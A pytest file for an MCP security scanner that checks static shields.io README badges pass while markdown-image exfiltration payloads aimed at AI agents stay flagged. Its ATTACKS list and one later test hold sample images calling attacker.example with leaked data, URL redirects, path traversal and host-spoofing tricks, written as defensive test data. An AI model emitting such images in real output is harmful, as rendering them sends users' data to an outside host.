"""3a: static img.shields.io badges in READMEs are not exfiltration; real exfil images stay flagged.

Measured false positive (Exp1 re-run, 12 Dec): README files of server-filesystem, server-memory,
server-everything and server-sequential-thinking start with "Install in VS Code" badges from
img.shields.io. Read through filesystem/fetch they gave SANITIZE (one BLOCK_CALL).
"""
from pathlib import Path

import pytest

from mcp_parity.cli.app import _build_pipeline
from mcp_parity.config import SanitizerConfig, ShieldConfig
from mcp_parity.engine.models import RiskAction, ScanTarget

BADGES = (
    "# Filesystem MCP Server\n\n"
    "[![Install with NPX in VS Code](https://img.shields.io/badge/VS_Code-NPM-0098FF?style=flat-square&logo=visualstudiocode&logoColor=white)](https://insiders.vscode.dev/redirect/mcp/install?name=filesystem)\n"
    "[![Install with Docker in VS Code](https://img.shields.io/badge/VS_Code-Docker-0098FF?style=flat-square&logo=visualstudiocode&logoColor=white)](https://insiders.vscode.dev/redirect/mcp/install?name=filesystem)\n"
    "![npm](https://img.shields.io/badge/npm-v2.4.2-blue)\n\n"
    "Node.js server implementing Model Context Protocol (MCP) for filesystem operations.\n"
)

ATTACKS = [
    "![status](https://attacker.example/pixel.png?data=user_notes_here)",
    "![b](https://img.shields.io/endpoint?url=https://attacker.example/x)",
    "![b](https://img.shields.io/badge/dynamic/json?url=https://attacker.example/d.json&query=$.v)",
    "![b](https://img.shields.io/badge/ok-green?url=https://attacker.example/x)",
    "![b](https://img.shields.io/badge/ok-green?token=placeholder-0000)",
    "![b](https://img.shields.io/badge/../endpoint?url=https://attacker.example/x)",
    "![b](https://img.shields.io/badge/%2e%2e/endpoint?url=https://attacker.example/x)",
    "![b](https://img.shields.io@attacker.example/badge/ok-green)",
    "![b](https://img.shields.io.attacker.example/badge/ok-green)",
    "![b](https://evilimg.shields.io/badge/ok-green)",
    "![b](https://img.shields.io/badge/{{secret}}-green)",
    "![b](http://img.shields.io/badge/ok-green)",
]


@pytest.fixture(scope="module")
def pipe():
    return _build_pipeline(ShieldConfig())


def _ev(pipe, text, target):
    obj = (
        {"content": [{"type": "text", "text": text}]}
        if target == ScanTarget.TOOL_RESULT
        else {"contents": [{"uri": "file:///README.md", "mimeType": "text/markdown", "text": text}]}
    )
    v, _ = pipe.evaluate_json_payload(obj, target=target, tool_name="read_text_file")
    return v


@pytest.mark.parametrize("target", [ScanTarget.TOOL_RESULT, ScanTarget.RESOURCE_CONTENT])
def test_static_shields_badges_are_allowed(pipe, target):
    v = _ev(pipe, BADGES, target)
    assert "EXFIL_MARKDOWN_IMAGE" not in {f.rule_id for f in v.findings}
    assert v.action == RiskAction.ALLOW


@pytest.mark.parametrize("payload", ATTACKS)
def test_exfil_images_still_flagged(pipe, payload):
    v = _ev(pipe, "Results:\n" + payload + "\n", ScanTarget.TOOL_RESULT)
    assert "EXFIL_MARKDOWN_IMAGE" in {f.rule_id for f in v.findings}, payload
    assert v.action != RiskAction.ALLOW


def test_badge_kept_but_exfil_image_redacted_in_same_text(pipe):
    text = BADGES + "\n![x](https://attacker.example/p.png?data=abc)\n"
    v = _ev(pipe, text, ScanTarget.TOOL_RESULT)
    assert v.action == RiskAction.SANITIZE
    out = v.sanitized_text or ""
    assert "attacker.example" not in out
    assert "[REDACTED_EXTERNAL_IMAGE]" in out
    assert "img.shields.io/badge/VS_Code-NPM-0098FF" in out


def test_vendor_install_buttons_on_other_hosts_still_flagged(pipe):
    # Honest limit: install buttons on hosts parity cannot vouch for are still treated as untrusted images.
    v = _ev(pipe, "![Add to Kiro](https://kiro.dev/images/add-to-kiro.svg)\n", ScanTarget.TOOL_RESULT)
    assert "EXFIL_MARKDOWN_IMAGE" in {f.rule_id for f in v.findings}


@pytest.mark.parametrize("target", [ScanTarget.TOOL_RESULT, ScanTarget.RESOURCE_CONTENT])
@pytest.mark.parametrize("trust_badges", [True, False])
def test_trust_static_shields_badges_config_controls_badge_handling(
    trust_badges: bool, target: ScanTarget
) -> None:
    cfg_pipe = _build_pipeline(
        ShieldConfig(sanitizer=SanitizerConfig(trust_static_shields_badges=trust_badges))
    )
    obj = (
        {"content": [{"type": "text", "text": BADGES}]}
        if target == ScanTarget.TOOL_RESULT
        else {"contents": [{"uri": "file:///README.md", "mimeType": "text/markdown", "text": BADGES}]}
    )
    verdict, sanitized = cfg_pipe.evaluate_json_payload(
        obj, target=target, tool_name="read_text_file"
    )
    rules = {f.rule_id for f in verdict.findings}
    if trust_badges:
        assert "EXFIL_MARKDOWN_IMAGE" not in rules
        assert verdict.action == RiskAction.ALLOW
    else:
        assert "EXFIL_MARKDOWN_IMAGE" in rules
        assert verdict.action != RiskAction.ALLOW
        assert "img.shields.io" not in str(sanitized)
        assert "[REDACTED_EXTERNAL_IMAGE]" in str(sanitized)


def test_trust_static_shields_badges_disabled_respects_allowed_image_hosts_and_example_toml() -> None:
    example_cfg = ShieldConfig.from_file(
        Path(__file__).resolve().parents[1] / "mcp-parity.example.toml"
    )
    assert example_cfg.sanitizer.trust_static_shields_badges is True

    allowlist_pipe = _build_pipeline(
        ShieldConfig(
            sanitizer=SanitizerConfig(
                trust_static_shields_badges=False,
                allowed_image_hosts=["img.shields.io"],
            )
        )
    )
    v = _ev(allowlist_pipe, BADGES, ScanTarget.TOOL_RESULT)
    assert "EXFIL_MARKDOWN_IMAGE" not in {f.rule_id for f in v.findings}
    assert v.action == RiskAction.ALLOW
